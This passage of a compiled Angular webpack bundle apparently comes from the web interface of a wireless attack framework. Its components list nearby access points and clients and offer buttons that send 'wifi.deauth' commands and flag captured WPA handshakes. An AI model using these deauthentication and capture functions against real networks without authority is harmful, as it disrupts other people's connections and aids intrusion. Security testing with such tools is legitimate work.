JuUmxiblE2SUZ3aVhDSTdYRzRnSUdScGMzQnNZWGs2SUhSaFlteGxPMXh1SUNCamJHVmhjam9nWW05MGFEdGNibjFjYmk1emFXZHVZV3d0YVc1a2FXTmhkRzl5TFMxM2NtRndjR1Z5SUM1emFXZHVZV3d0YVc1a2FXTmhkRzl5TFMxemRHVndJSHRjYmlBZ1pHbHpjR3hoZVRvZ2FXNXNhVzVsTFdKc2IyTnJPMXh1SUNCaVlXTnJaM0p2ZFc1a0xXTnZiRzl5T2lBak16SXpPRE5sTzF4dUlDQjNhV1IwYURvZ05YQjRPMXh1SUNCMGNtRnVjMmwwYVc5dU9pQm9aV2xuYUhRZ01DNHljeUJsWVhObExXbHVMVzkxZER0Y2JpQWdiV0Z5WjJsdUxYSnBaMmgwT2lBemNIZzdYRzRnSUcxaGNtZHBiaTFpYjNSMGIyMDZJRFJ3ZUR0Y2JpQWdkbVZ5ZEdsallXd3RZV3hwWjI0NklHSnZkSFJ2YlR0Y2JuMWNiaTV6YVdkdVlXd3RhVzVrYVdOaGRHOXlMUzEzY21Gd2NHVnlJQzV6YVdkdVlXd3RhVzVrYVdOaGRHOXlMUzF6ZEdWd09teGhjM1F0WTJocGJHUWdlMXh1SUNCdFlYSm5hVzR0Y21sbmFIUTZJREE3WEc1OVhHNHVjMmxuYm1Gc0xXbHVaR2xqWVhSdmNpMHRkM0poY0hCbGNpQXVjMmxuYm1Gc0xXbHVaR2xqWVhSdmNpMHRjM1JsY0M1emFXZHVZV3d0YVc1a2FXTmhkRzl5WDE5emRHVndNU0I3WEc0Z0lHaGxhV2RvZERvZ01uQjRPMXh1ZlZ4dUxuTnBaMjVoYkMxcGJtUnBZMkYwYjNJdExYZHlZWEJ3WlhJZ0xuTnBaMjVoYkMxcGJtUnBZMkYwYjNJdExYTjBaWEF1YzJsbmJtRnNMV2x1WkdsallYUnZjbDlmYzNSbGNESWdlMXh1SUNCb1pXbG5hSFE2SURWd2VEdGNibjFjYmk1emFXZHVZV3d0YVc1a2FXTmhkRzl5TFMxM2NtRndjR1Z5SUM1emFXZHVZV3d0YVc1a2FXTmhkRzl5TFMxemRHVndMbk5wWjI1aGJDMXBibVJwWTJGMGIzSmZYM04wWlhBeklIdGNiaUFnYUdWcFoyaDBPaUF4TUhCNE8xeHVmVnh1TG5OcFoyNWhiQzFwYm1ScFkyRjBiM0l0TFhkeVlYQndaWElnTG5OcFoyNWhiQzFwYm1ScFkyRjBiM0l0TFhOMFpYQXVjMmxuYm1Gc0xXbHVaR2xqWVhSdmNsOWZjM1JsY0RRZ2UxeHVJQ0JvWldsbmFIUTZJREUxY0hnN1hHNTlYRzR1YzJsbmJtRnNMV2x1WkdsallYUnZjaTB0ZDNKaGNIQmxjaTV6ZEdWd1gxOHhJQzVqZFhKeVpXNTBVM1JsY0NCN1hHNGdJR0poWTJ0bmNtOTFibVF0WTI5c2IzSTZJSEpsWkR0Y2JuMWNiaTV6YVdkdVlXd3RhVzVrYVdOaGRHOXlMUzEzY21Gd2NHVnlMbk4wWlhCZlh6SWdMbU4xY25KbGJuUlRkR1Z3SUh0Y2JpQWdZbUZqYTJkeWIzVnVaQzFqYjJ4dmNqb2dlV1ZzYkc5M08xeHVmVnh1TG5OcFoyNWhiQzFwYm1ScFkyRjBiM0l0TFhkeVlYQndaWEl1YzNSbGNGOWZNeUF1WTNWeWNtVnVkRk4wWlhBZ2UxeHVJQ0JpWVdOclozSnZkVzVrTFdOdmJHOXlPaUI1Wld4c2IzZG5jbVZsYmp0Y2JuMWNiaTV6YVdkdVlXd3RhVzVrYVdOaGRHOXlMUzEzY21Gd2NHVnlMbk4wWlhCZlh6UWdMbU4xY25KbGJuUlRkR1Z3SUh0Y2JpQWdZbUZqYTJkeWIzVnVaQzFqYjJ4dmNqb2daM0psWlc0N1hHNTlJbDE5ICovIiwiLnNpZ25hbC1pbmRpY2F0b3ItLXdyYXBwZXIge1xuICB3aWR0aDogMzBweDtcbiAgZGlzcGxheTogdGFibGUtY2VsbDtcbn1cblxuLnNpZ25hbC1pbmRpY2F0b3ItLXdyYXBwZXI6YWZ0ZXIge1xuICBjb250ZW50OiBcIlwiO1xuICBkaXNwbGF5OiB0YWJsZTtcbiAgY2xlYXI6IGJvdGg7XG59XG5cbi5zaWduYWwtaW5kaWNhdG9yLS13cmFwcGVyIC5zaWduYWwtaW5kaWNhdG9yLS1zdGVwIHtcbiAgZGlzcGxheTogaW5saW5lLWJsb2NrO1xuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzIzODNlO1xuICB3aWR0aDogNXB4O1xuICB0cmFuc2l0aW9uOiBoZWlnaHQgMC4ycyBlYXNlLWluLW91dDtcbiAgbWFyZ2luLXJpZ2h0OiAzcHg7XG4gIG1hcmdpbi1ib3R0b206IDRweDtcbiAgdmVydGljYWwtYWxpZ246IGJvdHRvbTtcbn1cblxuLnNpZ25hbC1pbmRpY2F0b3ItLXdyYXBwZXIgLnNpZ25hbC1pbmRpY2F0b3ItLXN0ZXA6bGFzdC1jaGlsZCB7XG4gIG1hcmdpbi1yaWdodDogMDtcbn1cblxuLnNpZ25hbC1pbmRpY2F0b3ItLXdyYXBwZXIgLnNpZ25hbC1pbmRpY2F0b3ItLXN0ZXAuc2lnbmFsLWluZGljYXRvcl9fc3RlcDEge1xuICBoZWlnaHQ6IDJweDtcbn1cblxuLnNpZ25hbC1pbmRpY2F0b3ItLXdyYXBwZXIgLnNpZ25hbC1pbmRpY2F0b3ItLXN0ZXAuc2lnbmFsLWluZGljYXRvcl9fc3RlcDIge1xuICBoZWlnaHQ6IDVweDtcbn1cblxuLnNpZ25hbC1pbmRpY2F0b3ItLXdyYXBwZXIgLnNpZ25hbC1pbmRpY2F0b3ItLXN0ZXAuc2lnbmFsLWluZGljYXRvcl9fc3RlcDMge1xuICBoZWlnaHQ6IDEwcHg7XG59XG5cbi5zaWduYWwtaW5kaWNhdG9yLS13cmFwcGVyIC5zaWduYWwtaW5kaWNhdG9yLS1zdGVwLnNpZ25hbC1pbmRpY2F0b3JfX3N0ZXA0IHtcbiAgaGVpZ2h0OiAxNXB4O1xufVxuXG4uc2lnbmFsLWluZGljYXRvci0td3JhcHBlci5zdGVwX18xIC5jdXJyZW50U3RlcCB7XG4gIGJhY2tncm91bmQtY29sb3I6IHJlZDtcbn1cblxuLnNpZ25hbC1pbmRpY2F0b3ItLXdyYXBwZXIuc3RlcF9fMiAuY3VycmVudFN0ZXAge1xuICBiYWNrZ3JvdW5kLWNvbG9yOiB5ZWxsb3c7XG59XG5cbi5zaWduYWwtaW5kaWNhdG9yLS13cmFwcGVyLnN0ZXBfXzMgLmN1cnJlbnRTdGVwIHtcbiAgYmFja2dyb3VuZC1jb2xvcjogeWVsbG93Z3JlZW47XG59XG5cbi5zaWduYWwtaW5kaWNhdG9yLS13cmFwcGVyLnN0ZXBfXzQgLmN1cnJlbnRTdGVwIHtcbiAgYmFja2dyb3VuZC1jb2xvcjogZ3JlZW47XG59XG5cbiJdfQ== */"

/***/ }),

/***/ "./src/app/components/signal-indicator/signal-indicator.component.ts":
/*!***************************************************************************!*\
  !*** ./src/app/components/signal-indicator/signal-indicator.component.ts ***!
  \***************************************************************************/
/*! exports provided: SignalIndicatorComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "SignalIndicatorComponent", function() { return SignalIndicatorComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var SignalIndicatorComponent = /** @class */ (function () {
    function SignalIndicatorComponent() {
        this.signal = 0;
    }
    SignalIndicatorComponent.prototype.ngOnChanges = function (changes) {
        if (changes.signalstrength) {
            this.signal = this._calculateStrength(changes.signalstrength.currentValue);
        }
    };
    // ref. https://www.metageek.com/training/resources/understanding-rssi-2.html
    SignalIndicatorComponent.prototype._calculateStrength = function (value) {
        if (value >= -67)
            return 4;
        else if (value >= -70)
            return 3;
        else if (value >= -80)
            return 2;
        else
            return 1;
    };
    tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Input"])(),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:type", Number)
    ], SignalIndicatorComponent.prototype, "signalstrength", void 0);
    SignalIndicatorComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-signal-indicator',
            template: __webpack_require__(/*! ./signal-indicator.component.html */ "./src/app/components/signal-indicator/signal-indicator.component.html"),
            styles: [__webpack_require__(/*! ./signal-indicator.component.scss */ "./src/app/components/signal-indicator/signal-indicator.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [])
    ], SignalIndicatorComponent);
    return SignalIndicatorComponent;
}());



/***/ }),

/***/ "./src/app/components/size.pipe.ts":
/*!*****************************************!*\
  !*** ./src/app/components/size.pipe.ts ***!
  \*****************************************/
/*! exports provided: SizePipe */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "SizePipe", function() { return SizePipe; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var SizePipe = /** @class */ (function () {
    function SizePipe() {
        this.units = [
            'B',
            'KB',
            'MB',
            'GB',
            'TB',
            'PB'
        ];
    }
    SizePipe.prototype.transform = function (bytes, precision) {
        if (bytes === void 0) { bytes = 0; }
        if (precision === void 0) { precision = 2; }
        var sbytes = String(bytes);
        if (isNaN(parseFloat(sbytes)) || !isFinite(bytes))
            return sbytes;
        else if (bytes == 0)
            return '0';
        var unit = 0;
        while (bytes >= 1024) {
            bytes /= 1024;
            unit++;
        }
        return bytes.toFixed(+precision) + ' ' + this.units[unit];
    };
    SizePipe = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Pipe"])({ name: 'size' })
    ], SizePipe);
    return SizePipe;
}());



/***/ }),

/***/ "./src/app/components/sortable-column/sortable-column.component.html":
/*!***************************************************************************!*\
  !*** ./src/app/components/sortable-column/sortable-column.component.html ***!
  \***************************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<span style=\"cursor: pointer\" class=\"nowrap\">\r\n  <ng-content></ng-content>\r\n  <span style=\"margin-left:5px\">\r\n    <i class=\"fa fa-chevron-up\" *ngIf=\"sortDirection === 'desc'\" ></i>\r\n    <i class=\"fa fa-chevron-down\" *ngIf=\"sortDirection === 'asc'\"></i>\r\n  </span>\r\n</span>\r\n"

/***/ }),

/***/ "./src/app/components/sortable-column/sortable-column.component.ts":
/*!*************************************************************************!*\
  !*** ./src/app/components/sortable-column/sortable-column.component.ts ***!
  \*************************************************************************/
/*! exports provided: SortableColumnComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "SortableColumnComponent", function() { return SortableColumnComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");



var SortableColumnComponent = /** @class */ (function () {
    function SortableColumnComponent(sortService) {
        this.sortService = sortService;
        this.sortDirection = '';
        this.sortType = '';
    }
    SortableColumnComponent.prototype.sort = function () {
        this.sortDirection = this.sortDirection === 'asc' ? 'desc' : 'asc';
        this.sortService.emitSort({
            field: this.columnName,
            direction: this.sortDirection,
            type: this.sortType,
        });
    };
    SortableColumnComponent.prototype.ngOnInit = function () {
        var _this = this;
        // subscribe to sort changes so we can react when other columns are sorted
        this.sortService.onSort.subscribe(function (event) {
            // reset this column's sort direction to hide the sort icons
            if (_this.columnName != event.field) {
                _this.sortDirection = '';
            }
        });
    };
    SortableColumnComponent.prototype.ngOnDestroy = function () {
    };
    tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Input"])('sortable-column'),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:type", String)
    ], SortableColumnComponent.prototype, "columnName", void 0);
    tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Input"])('sort-direction'),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:type", String)
    ], SortableColumnComponent.prototype, "sortDirection", void 0);
    tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Input"])('sort-type'),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:type", String)
    ], SortableColumnComponent.prototype, "sortType", void 0);
    tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["HostListener"])('click'),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:type", Function),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", []),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:returntype", void 0)
    ], SortableColumnComponent.prototype, "sort", null);
    SortableColumnComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: '[sortable-column]',
            template: __webpack_require__(/*! ./sortable-column.component.html */ "./src/app/components/sortable-column/sortable-column.component.html")
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_sort_service__WEBPACK_IMPORTED_MODULE_2__["SortService"]])
    ], SortableColumnComponent);
    return SortableColumnComponent;
}());



/***/ }),

/***/ "./src/app/components/unbash.pipe.ts":
/*!*******************************************!*\
  !*** ./src/app/components/unbash.pipe.ts ***!
  \*******************************************/
/*! exports provided: UnbashPipe */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "UnbashPipe", function() { return UnbashPipe; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var UnbashPipe = /** @class */ (function () {
    function UnbashPipe() {
    }
    // https://stackoverflow.com/questions/25245716/remove-all-ansi-colors-styles-from-strings
    UnbashPipe.prototype.transform = function (data) {
        return String(data).replace(/[\u001b\u009b][[()#;?]*(?:[0-9]{1,4}(?:;[0-9]{0,4})*)?[0-9A-ORZcf-nqry=><]/g, '');
    };
    UnbashPipe = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Pipe"])({ name: 'unbash' })
    ], UnbashPipe);
    return UnbashPipe;
}());



/***/ }),

/***/ "./src/app/components/wifi-table/wifi-table.component.html":
/*!*****************************************************************!*\
  !*** ./src/app/components/wifi-table/wifi-table.component.html ***!
  \*****************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"table-responsive\">\r\n  <table class=\"table table-dark table-sm\">\r\n    <thead>\r\n      <tr>\r\n        <th width=\"1%\" sortable-column=\"rssi\" sort-direction=\"asc\">RSSI</th>\r\n        <th sortable-column=\"mac\">BSSID</th>\r\n        <th sortable-column=\"hostname\">ESSID</th>\r\n        <th sortable-column=\"vendor\">Vendor</th>\r\n        <th sortable-column=\"encryption\" style=\"text-align:center\">Encryption</th>\r\n\r\n        <th width=\"1%\" *ngIf=\"hopping\" sortable-column=\"channel\">Ch</th>\r\n        <th width=\"1%\" *ngIf=\"!hopping\">\r\n          <button type=\"button\" class=\"btn btn-dark btn-sm\" (click)=\"api.cmd('wifi.recon.channel clear')\" placement=\"right\" ngbTooltip=\"Restore channel hopping.\">\r\n            <i class=\"fas fa-broadcast-tower\"></i>\r\n          </button>\r\n        </th>\r\n\r\n        <th width=\"1%\" sortable-column=\"clients\">Clients</th>\r\n        <th sortable-column=\"sent\">Sent</th>\r\n        <th sortable-column=\"received\">Recvd</th>\r\n        <th sortable-column=\"last_seen\">Seen</th>\r\n      </tr>\r\n    </thead>\r\n    <tbody>\r\n\r\n      <tr *ngIf=\"aps && aps.length == 0\">\r\n        <td colspan=\"11\" align=\"center\">\r\n          <i>empty</i>\r\n        </td>\r\n      </tr>\r\n\r\n      <ng-container *ngFor=\"let ap of aps | search: omnibar.query\">\r\n        <tr *ngIf=\"(!currAP || currAP.mac == ap.mac) && (!wifi || wifi.state.channels.includes(ap.channel))\" [class.alive]=\"ap | alive:1000\">\r\n          <td>\r\n            <ui-signal-indicator [signalstrength]=\"ap.rssi\"></ui-signal-indicator>\r\n          </td>\r\n          <td>\r\n            <div ngbDropdown [open]=\"visibleMenu == ap.mac\">\r\n              <button class=\"btn btn-sm btn-dark btn-action\" ngbDropdownToggle (click)=\"visibleMenu = (visibleMenu == ap.mac ? null : ap.mac)\">\r\n                {{ ap.mac | uppercase }}\r\n              </button>\r\n              <div ngbDropdownMenu class=\"menu-dropdown\">\r\n                <ul>\r\n                  <li>\r\n                    <a (click)=\"visibleMenu = null; clipboard.copy(ap.mac.toUpperCase())\">Copy</a>\r\n                  </li>\r\n                  <li>\r\n                    <a (click)=\"api.cmd('wifi.assoc ' + ap.mac); visibleMenu = null;\">Associate</a>\r\n                  </li>\r\n                  <li *ngIf=\"ap.clients.length > 0\">\r\n                    <a (click)=\"api.cmd('wifi.deauth ' + ap.mac); visibleMenu = null;\">Deauthenticate Clients</a>\r\n                  </li>\r\n                  <li>\r\n                    <a (click)=\"setAlias(ap); visibleMenu = null;\">Set Alias</a>\r\n                  </li>\r\n                </ul>\r\n              </div>\r\n            </div>\r\n          </td>\r\n\r\n          <td [class.empty]=\"ap.hostname === '<hidden>'\">\r\n            {{ ap.hostname }}\r\n            <span *ngIf=\"ap.alias\" class=\"badge badge-pill badge-secondary\" style=\"margin-left:5px\">{{ ap.alias }}</span>\r\n          </td>\r\n\r\n          <td [class.empty]=\"!ap.vendor\">\r\n            {{ ap.vendor ? ap.vendor : 'unknown' }}\r\n          </td>\r\n\r\n          <td align=\"center\" class=\"nowrap\">\r\n            <i *ngIf=\"ap.encryption === 'OPEN'\" class=\"fas fa-unlock empty\" placement=\"top\" ngbTooltip=\"Open Network\"></i>\r\n\r\n            <span *ngIf=\"ap.encryption !== 'OPEN'\" ngbTooltip=\"{{ ap.cipher }}, {{ ap.authentication}}\">\r\n              <i *ngIf=\"ap.handshake\" style=\"color: red; margin-right: 5px\" ngbTooltip=\"WPA key material captured to {{ api.env('wifi.handshakes.file') }}\" class=\"fas fa-key\"></i>\r\n              {{ ap.encryption }}\r\n            </span>\r\n\r\n            <div ngbDropdown *ngIf=\"(ap.wps | json) != '{}'\" [open]=\"visibleWPS == ap.mac\" placement=\"left\" style=\"display: inline\">\r\n              <button ngbDropdownToggle \r\n                class=\"btn btn-sm badge badge-secondary btn-action drop-small btn-tiny\" \r\n                (click)=\"visibleWPS = (visibleWPS == ap.mac ? null : ap.mac)\">\r\n                WPS \r\n              </button>\r\n\r\n              <div ngbDropdownMenu class=\"menu-dropdown\">\r\n                <table class=\"table table-sm table-dark\">\r\n                  <tbody>\r\n                    <tr *ngFor=\"let item of ap.wps | keyvalue\">\r\n                      <th>{{ item.key }}</th>\r\n                      <td>{{ item.value }}</td>\r\n                    </tr>\r\n                  </tbody>\r\n                </table>\r\n              </div>\r\n            </div>\r\n\r\n          </td>\r\n          \r\n          <td *ngIf=\"hopping\" align=\"center\">\r\n            <button type=\"button\" class=\"btn btn-dark btn-sm btn-action\" (click)=\"api.cmd('wifi.recon.channel ' + ap.channel)\" ngbTooltip=\"Stay on channel {{ ap.channel }}.\">\r\n              {{ ap.channel }}\r\n            </button>\r\n          </td>\r\n          <td *ngIf=\"!hopping\" align=\"center\">\r\n            {{ ap.channel }}\r\n          </td>\r\n\r\n          <td [class.empty]=\"ap.clients.length == 0\" align=\"center\">\r\n            <span *ngIf=\"ap.clients.length == 0\">0</span>\r\n            <span *ngIf=\"ap.clients.length > 0\">\r\n              <span style=\"cursor:pointer;\" class=\"badge badge-danger\" (click)=\"currAP = (currAP ? null : ap)\">\r\n                {{ ap.clients.length }}\r\n                <i *ngIf=\"!currAP\" class=\"fas fa-angle-right\"></i>\r\n                <i *ngIf=\"currAP && currAP.mac == ap.mac\" class=\"fas fa-angle-down\"></i>\r\n              </span>\r\n            </span>\r\n          </td>\r\n\r\n          <td [class.empty]=\"!ap.sent\">{{ ap.sent | size }}</td>\r\n          <td [class.empty]=\"!ap.received\">{{ ap.received | size }}</td>\r\n          <td class=\"time\">{{ ap.last_seen | date: 'HH:mm:ss' }}</td>\r\n\r\n        </tr>\r\n      </ng-container>\r\n    </tbody>\r\n  </table>\r\n  \r\n  <table *ngIf=\"currAP\" class=\"table table-sm table-dark\">\r\n    <thead>\r\n      <tr>\r\n        <th style=\"width:1%\">RSSI</th>\r\n        <th style=\"width:1%\">MAC</th>\r\n        <th>Vendor</th>\r\n        <th>Sent</th>\r\n        <th>Recvd</th>\r\n        <th style=\"width:1%\" class=\"nowrap\">First Seen</th>\r\n        <th style=\"width:1%\" class=\"nowrap\">Last Seen</th>\r\n      </tr>\r\n    </thead>\r\n    <tbody>\r\n      <tr *ngIf=\"currAP.clients.length == 0\">\r\n        <td colspan=\"2\" align=\"center\">\r\n          <i>empty</i>\r\n        </td>\r\n      </tr>\r\n\r\n      <tr *ngFor=\"let client of currAP.clients | search: omnibar.query\">\r\n        <td>\r\n          <ui-signal-indicator [signalstrength]=\"client.rssi\"></ui-signal-indicator>\r\n        </td>\r\n        <td class=\"nowrap\">\r\n          <span ngbDropdown [open]=\"visibleClientMenu == client.mac\">\r\n            <button class=\"btn btn-sm btn-dark btn-action\" ngbDropdownToggle (click)=\"visibleClientMenu = (visibleClientMenu == client.mac ? null : client.mac)\">\r\n              {{ client.mac | uppercase }}\r\n            </button>\r\n            <div ngbDropdownMenu class=\"menu-dropdown\">\r\n              <ul>\r\n                <li>\r\n                  <a (click)=\"visibleMenu = null; clipboard.copy(client.mac.toUpperCase())\">Copy</a>\r\n                </li>\r\n                <li>\r\n                  <a (click)=\"setAlias(client); visibleClientMenu = null;\">Set Alias</a>\r\n                </li>\r\n                <li>\r\n                  <a (click)=\"api.cmd('wifi.deauth ' + client.mac); visibleClientMenu = null;\">Deauthenticate</a>\r\n                </li>\r\n              </ul>\r\n            </div>\r\n          </span>  \r\n\r\n          <span *ngIf=\"client.alias\" (click)=\"setAlias(client)\" class=\"badge badge-pill badge-secondary\" style=\"margin-left: 5px; cursor:pointer\">\r\n            {{ client.alias }}\r\n          </span>\r\n        </td>\r\n        <td [class.empty]=\"!client.vendor\">\r\n          {{ client.vendor ? client.vendor : 'unknown' }}\r\n        </td>\r\n        <td class=\"nowrap\" [class.empty]=\"!client.sent\">{{ client.sent | size }}</td>\r\n        <td class=\"nowrap\" [class.empty]=\"!client.received\">{{ client.received | size }}</td>\r\n        <td>\r\n          {{ client.first_seen | date: 'HH:mm:ss' }}\r\n        </td>\r\n        <td>\r\n          {{ client.last_seen | date: 'HH:mm:ss' }}\r\n        </td>\r\n      </tr>\r\n    </tbody>\r\n  </table>\r\n</div>\r\n\r\n<div id=\"inputModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"inputModalTitle\">\r\n  <div class=\"modal-dialog\" role=\"document\">\r\n    <div class=\"modal-content\">\r\n      <div class=\"modal-header\">\r\n        <div class=\"modal-title\">\r\n          <h5 id=\"inputModalTitle\"></h5>\r\n        </div>\r\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\r\n          <span aria-hidden=\"true\">&times;</span>\r\n        </button>\r\n      </div>\r\n      <div class=\"modal-body\">\r\n        <form (ngSubmit)=\"doSetAlias()\">\r\n          <div class=\"form-group row\">\r\n            <div class=\"col\">\r\n              <input type=\"text\" class=\"form-control param-input\" id=\"in\" value=\"\">\r\n              <input type=\"hidden\" id=\"inhost\" value=\"\">\r\n            </div>\r\n          </div>\r\n          <div class=\"text-right\">\r\n            <button type=\"submit\" class=\"btn btn-dark\">Ok</button>\r\n          </div>\r\n        </form>\r\n      </div>\r\n    </div>\r\n  </div>\r\n</div>\r\n\r\n"

/***/ }),

/***/ "./src/app/components/wifi-table/wifi-table.component.scss":
/*!*****************************************************************!*\
  !*** ./src/app/components/wifi-table/wifi-table.component.scss ***!
  \*****************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IiIsImZpbGUiOiJzcmMvYXBwL2NvbXBvbmVudHMvd2lmaS10YWJsZS93aWZpLXRhYmxlLmNvbXBvbmVudC5zY3NzIn0= */"

/***/ }),

/***/ "./src/app/components/wifi-table/wifi-table.component.ts":
/*!***************************************************************!*\
  !*** ./src/app/components/wifi-table/wifi-table.component.ts ***!
  \***************************************************************/
/*! exports provided: WifiTableComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "WifiTableComponent", function() { return WifiTableComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");
/* harmony import */ var _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../../services/clipboard.service */ "./src/app/services/clipboard.service.ts");






var WifiTableComponent = /** @class */ (function () {
    function WifiTableComponent(api, sortService, omnibar, clipboard) {
        this.api = api;
        this.sortService = sortService;
        this.omnibar = omnibar;
        this.clipboard = clipboard;
        this.aps = [];
        this.visibleWPS = null;
        this.visibleClients = {};
        this.visibleMenu = null;
        this.visibleClientMenu = null;
        this.currAP = null;
        this.hopping = true;
        this.sort = { field: 'rssi', direction: 'asc', type: '' };
        this.update(this.api.session);
    }
    WifiTableComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.api.onNewData.subscribe(function (session) {
            _this.update(session);
        });
        this.sortSub = this.sortService.onSort.subscribe(function (event) {
            _this.sort = event;
            _this.sortService.sort(_this.aps, event);
        });
    };
    WifiTableComponent.prototype.ngOnDestroy = function () {
        this.sortSub.unsubscribe();
    };
    WifiTableComponent.prototype.setAlias = function (host) {
        $('#in').val(host.alias);
        $('#inhost').val(host.mac);
        $('#inputModalTitle').html('Set alias for ' + host.mac);
        $('#inputModal').modal('show');
    };
    WifiTableComponent.prototype.doSetAlias = function () {
        $('#inputModal').modal('hide');
        var mac = $('#inhost').val();
        var alias = $('#in').val();
        if (alias.trim() == "")
            alias = '""';
        this.api.cmd("alias " + mac + " " + alias);
    };
    WifiTableComponent.prototype.update = function (session) {
        this.wifi = this.api.module('wifi');
        if (this.wifi && this.wifi.state && this.wifi.state.channels) {
            this.hopping = this.wifi.state.channels.length > 1;
        }
        if ($('.menu-dropdown').is(':visible'))
            return;
        var aps = session.wifi['aps'];
        if (aps.length == 0)
            this.currAP = null;
        this.aps = aps;
        this.sortService.sort(this.aps, this.sort);
        if (this.currAP != null) {
            for (var i = 0; i < this.aps.length; i++) {
                var ap = this.aps[i];
                if (ap.mac == this.currAP.mac) {
                    this.currAP = ap;
                    break;
                }
            }
            this.sortService.sort(this.currAP.clients, this.sort);
        }
    };
    WifiTableComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-wifi-table',
            template: __webpack_require__(/*! ./wifi-table.component.html */ "./src/app/components/wifi-table/wifi-table.component.html"),
